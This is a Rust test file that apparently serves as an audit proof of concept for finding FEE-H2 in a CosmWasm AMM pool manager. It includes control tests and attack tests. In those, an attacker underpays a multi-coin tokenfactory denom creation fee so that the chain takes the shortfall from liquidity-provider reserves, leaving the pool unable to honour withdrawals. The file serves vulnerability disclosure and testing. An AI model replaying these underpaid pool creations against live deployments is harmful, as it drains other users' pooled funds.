//! FEE-H2: when the pool creation fee denom is one of several coins of the chain's tokenfactory
//! `denom_creation_fee`, `validate_fees_are_paid` forces the user to pay EXACTLY the pool creation
//! fee in that denom and accepts the tokenfactory fee if ANY single entry is matched (the entry in
//! the pool-fee denom is even matched by the pool-fee payment itself). The chain then charges the
//! whole `denom_creation_fee` (every coin) from the pool manager on MsgCreateDenom, so the unpaid
//! part comes out of the pooled LP reserves.
//!
//! Chain model: StargateMock extended (packages/common-testing) so denom_creation_fee is the
//! sdk.Coins [8888 uom, 500 uweth] and MsgCreateDenom charges both coins from the creator.
use std::cell::RefCell;

use cosmwasm_std::{coin, Addr, Coin, Decimal};

use amm::fee::{Fee, PoolFee};
use amm::pool_manager::PoolType;
use common_testing::multi_test::stargate_mock::StargateMock;

use crate::tests::suite::TestingSuite;

const TF_UOM: u128 = 8888; // tokenfactory denom creation fee, coin 1
const TF_UWETH: u128 = 500; // tokenfactory denom creation fee, coin 2
const LIQ: u128 = 20_000; // LP liquidity per asset in the victim pool
const VICTIM_POOL: &str = "o.omweth";

fn mock() -> StargateMock {
    StargateMock::new("uom".to_string(), TF_UOM.to_string())
        .with_extra_denom_creation_fee("uweth".to_string(), TF_UWETH.to_string())
}

fn fees() -> PoolFee {
    PoolFee {
        protocol_fee: Fee { share: Decimal::zero() },
        swap_fee: Fee { share: Decimal::permille(3) },
        burn_fee: Fee { share: Decimal::zero() },
        extra_fees: vec![],
    }
}

fn bal(suite: &mut TestingSuite, who: &Addr, denom: &str) -> u128 {
    let v = RefCell::new(0u128);
    suite.query_balance(&who.to_string(), denom, |r| *v.borrow_mut() = r.unwrap().amount.u128());
    v.into_inner()
}

fn ledger(suite: &mut TestingSuite, pid: &str) -> Vec<Coin> {
    let v = RefCell::new(vec![]);
    suite.query_pools(Some(pid.to_string()), None, None, |r| {
        *v.borrow_mut() = r.unwrap().pools[0].pool_info.assets.clone();
    });
    v.into_inner()
}

fn ledger_amount(suite: &mut TestingSuite, pid: &str, denom: &str) -> u128 {
    ledger(suite, pid)
        .iter()
        .find(|c| c.denom == denom)
        .unwrap()
        .amount
        .u128()
}

fn create(
    suite: &mut TestingSuite,
    sender: &Addr,
    id: &str,
    funds: Vec<Coin>,
) -> Result<(), String> {
    let out = RefCell::new(Ok(()));
    suite.create_pool(
        sender,
        vec!["uusd".to_string(), "uluna".to_string()],
        vec![6u8, 6u8],
        fees(),
        PoolType::ConstantProduct,
        Some(id.to_string()),
        funds,
        |r| {
            if let Err(e) = r {
                *out.borrow_mut() = Err(format!("{e:?}"));
            }
        },
    );
    out.into_inner()
}

/// Deploys the system with the (suite default) pool creation fee of 1000 uusd, which is NOT a
/// tokenfactory fee denom, so creation goes through the all() branch and is paid in full.
/// An honest LP creates and seeds a uom/uweth pool with LIQ of each asset.
fn setup() -> (TestingSuite, Addr, Addr, Addr) {
    let mut suite = TestingSuite::default_with_balances(
        vec![
            coin(1_000_000_000u128, "uom"),
            coin(1_000_000_000u128, "uweth"),
            coin(1_000_000_000u128, "uusd"),
            coin(1_000_000_000u128, "uluna"),
        ],
        mock(),
    );
    let owner = suite.creator();
    let lp = suite.senders[1].clone();
    let attacker = suite.senders[2].clone();
    suite.instantiate_default().add_one_epoch();

    suite.create_pool(
        &lp,
        vec!["uom".to_string(), "uweth".to_string()],
        vec![6u8, 6u8],
        fees(),
        PoolType::ConstantProduct,
        Some("omweth".to_string()),
        vec![coin(1000, "uusd"), coin(TF_UOM, "uom"), coin(TF_UWETH, "uweth")],
        |r| {
            r.unwrap();
        },
    );
    suite.provide_liquidity(
        &lp,
        VICTIM_POOL.to_string(),
        None,
        None,
        None,
        None,
        vec![coin(LIQ, "uom"), coin(LIQ, "uweth")],
        |r| {
            r.unwrap();
        },
    );
    (suite, owner, lp, attacker)
}

/// CONTROL: pool fee denom (uusd) not among the tokenfactory fee coins -> every coin is charged to
/// the creator; creating another pool leaves the pool manager's reserves untouched.
#[test]
fn scsi_fee_h2_control_full_fee_path_keeps_reserves() {
    let (mut suite, _owner, _lp, attacker) = setup();
    let pm = suite.pool_manager_addr.clone();
    let uom0 = bal(&mut suite, &pm, "uom");
    let weth0 = bal(&mut suite, &pm, "uweth");
    assert_eq!(uom0, LIQ);
    assert_eq!(weth0, LIQ);

    // underpaying the tokenfactory fee is rejected in this branch
    assert!(create(
        &mut suite,
        &attacker,
        "ctlbad",
        vec![coin(1000, "uusd"), coin(TF_UWETH, "uweth")]
    )
    .unwrap_err()
    .contains("token factory lp denom creation fee was not paid"));

    create(
        &mut suite,
        &attacker,
        "ctl",
        vec![coin(1000, "uusd"), coin(TF_UOM, "uom"), coin(TF_UWETH, "uweth")],
    )
    .unwrap();
    assert_eq!(bal(&mut suite, &pm, "uom"), uom0);
    assert_eq!(bal(&mut suite, &pm, "uweth"), weth0);
    assert_eq!(ledger_amount(&mut suite, VICTIM_POOL, "uom"), bal(&mut suite, &pm, "uom"));
    println!("[control] full-fee creation: pool-manager uom {uom0} -> {uom0}, uweth {weth0} -> {weth0}");

    // CONTROL 2: in a fresh deployment where the pool fee is in uom but there are no reserves,
    // the exact same underpaid creation fails: the shortfall really is funded by LP reserves.
    let mut fresh = TestingSuite::default_with_balances(
        vec![coin(1_000_000_000u128, "uom"), coin(1_000_000_000u128, "uweth")],
        mock(),
    );
    let o = fresh.creator();
    let a = fresh.senders[2].clone();
    fresh.instantiate_default();
    fresh.update_config(&o, None, None, Some(coin(1000, "uom")), None, |r| {
        r.unwrap();
    });
    let err = create(&mut fresh, &a, "x", vec![coin(1000, "uom"), coin(TF_UWETH, "uweth")])
        .unwrap_err();
    println!("[control2] same underpaid creation with empty pool manager fails: {err}");
}

/// ATTACK: pool creation fee = 1000 uom (uom is also a tokenfactory fee coin). The attacker pays
/// [1000 uom, 500 uweth] instead of 1000 uom + [8888 uom, 500 uweth]; the chain takes the
/// missing 8888 uom from the LP reserves. Repeating it makes the pool insolvent and the LP's
/// withdrawal fails.
#[test]
fn scsi_fee_h2_underpaid_tf_fee_drains_lp_reserves() {
    let (mut suite, owner, lp, attacker) = setup();
    let pm = suite.pool_manager_addr.clone();
    suite.update_config(&owner, None, None, Some(coin(1000, "uom")), None, |r| {
        r.unwrap();
    });

    // the honest full payment is not even accepted in this branch (exact pool-fee match)
    assert!(create(
        &mut suite,
        &lp,
        "honest",
        vec![coin(1000 + TF_UOM, "uom"), coin(TF_UWETH, "uweth")]
    )
    .unwrap_err()
    .contains("Invalid pool creation fee, expected 1000 got 9888"));

    let uom0 = bal(&mut suite, &pm, "uom");
    let att0 = bal(&mut suite, &attacker, "uom");
    let fc = suite.fee_collector_addr.clone();
    let fc0 = bal(&mut suite, &fc, "uom");

    create(&mut suite, &attacker, "a1", vec![coin(1000, "uom"), coin(TF_UWETH, "uweth")]).unwrap();

    let uom1 = bal(&mut suite, &pm, "uom");
    let att1 = bal(&mut suite, &attacker, "uom");
    let fc1 = bal(&mut suite, &fc, "uom");
    let led = ledger_amount(&mut suite, VICTIM_POOL, "uom");
    println!(
        "[attack#1] attacker paid {} uom (+{} uweth); fee collector +{} uom; pool-manager uom bank {} -> {}; victim pool uom ledger {}",
        att0 - att1, TF_UWETH, fc1 - fc0, uom0, uom1, led
    );
    assert_eq!(att0 - att1, 1000); // attacker did not pay the 8888 uom tokenfactory coin
    assert_eq!(fc1 - fc0, 1000);
    assert_eq!(uom0 - uom1, TF_UOM); // the unpaid coin was taken from LP reserves
    assert_eq!(led, LIQ); // ledger unchanged
    assert!(uom1 < led); // INV: bank >= sum(ledgers) broken

    create(&mut suite, &attacker, "a2", vec![coin(1000, "uom"), coin(TF_UWETH, "uweth")]).unwrap();
    let uom2 = bal(&mut suite, &pm, "uom");
    println!(
        "[attack#2] pool-manager uom bank {} (ledger {}), deficit {}",
        uom2,
        LIQ,
        LIQ - uom2
    );
    assert_eq!(uom2, LIQ - 2 * TF_UOM);

    // The victim LP can no longer withdraw: the pool owes LIQ uom pro-rata but the bank has less.
    let lp_denom = suite.get_lp_denom("o.omweth".to_string());
    let lp_bal = bal(&mut suite, &lp, &lp_denom);
    let err = RefCell::new(String::new());
    suite.withdraw_liquidity(&lp, VICTIM_POOL.to_string(), vec![coin(lp_bal, &lp_denom)], |r| {
        *err.borrow_mut() = format!("{:?}", r.unwrap_err());
    });
    println!("[impact] LP withdraw of {lp_bal} LP fails: {}", err.borrow());
    assert!(err.borrow().contains("insufficient funds") || err.borrow().contains("Overflow"));
}

/// VARIANT: pool creation fee == tokenfactory uom coin (8888 uom). The any() check matches the uom
/// entry with the pool-fee payment itself, so paying only [8888 uom] passes; the chain then takes
/// 8888 uom AND 500 uweth from the reserves.
#[test]
fn scsi_fee_h2_variant_double_count_pays_nothing_for_tf_fee() {
    let (mut suite, owner, _lp, attacker) = setup();
    let pm = suite.pool_manager_addr.clone();
    suite.update_config(&owner, None, None, Some(coin(TF_UOM, "uom")), None, |r| {
        r.unwrap();
    });
    let uom0 = bal(&mut suite, &pm, "uom");
    let weth0 = bal(&mut suite, &pm, "uweth");
    let att_weth0 = bal(&mut suite, &attacker, "uweth");
    create(&mut suite, &attacker, "v1", vec![coin(TF_UOM, "uom")]).unwrap();
    let uom1 = bal(&mut suite, &pm, "uom");
    let weth1 = bal(&mut suite, &pm, "uweth");
    println!(
        "[variant] attacker paid only {} uom; pool-manager uom {} -> {}, uweth {} -> {} (ledgers {} / {})",
        TF_UOM,
        uom0,
        uom1,
        weth0,
        weth1,
        ledger_amount(&mut suite, VICTIM_POOL, "uom"),
        ledger_amount(&mut suite, VICTIM_POOL, "uweth")
    );
    assert_eq!(bal(&mut suite, &attacker, "uweth"), att_weth0);
    assert_eq!(uom0 - uom1, TF_UOM);
    assert_eq!(weth0 - weth1, TF_UWETH);
    assert_eq!(ledger_amount(&mut suite, VICTIM_POOL, "uweth"), LIQ);
}
